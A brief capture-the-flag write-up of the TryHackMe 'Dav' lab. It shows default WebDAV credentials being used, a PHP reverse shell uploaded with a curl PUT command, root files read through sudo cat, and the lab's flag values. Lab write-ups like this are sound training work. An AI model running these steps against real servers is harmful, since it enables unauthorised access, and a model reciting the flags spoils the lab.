TryHackMe - Dav
Enumeration
Port 80 open - Apache/2.4.18 (Ubuntu)
Found /webdav/ directory listing
Found passwd.dav file contains credentials
Credentials
wampp:xampp
Exploitation - WebDAV Upload
Uploaded PHP reverse shell via WebDAV using PUT:

curl -u "wampp:xampp" -T aa.php http://10.112.186.62/webdav/aa.php -v
Response: HTTP/1.1 201 Created

Accessed shell at:

http://10.112.186.62/webdav/aa.php
Got shell as www-data.

Privilege Escalation
Checked sudo permissions, found sudo /bin/cat allowed.

python3 -c 'import pty; pty.spawn("/bin/bash")'
sudo /bin/cat /root/root.txt
Flags
User: 449b40fe93f78a938523b7e4dcd66d2a
Root: 101101dc16b0cd65ba0b8a2af7afa5

Root Cause
WebDAV enabled with weak default credentials allowed file upload leading to RCE, plus misconfigured sudo allowed reading root files.

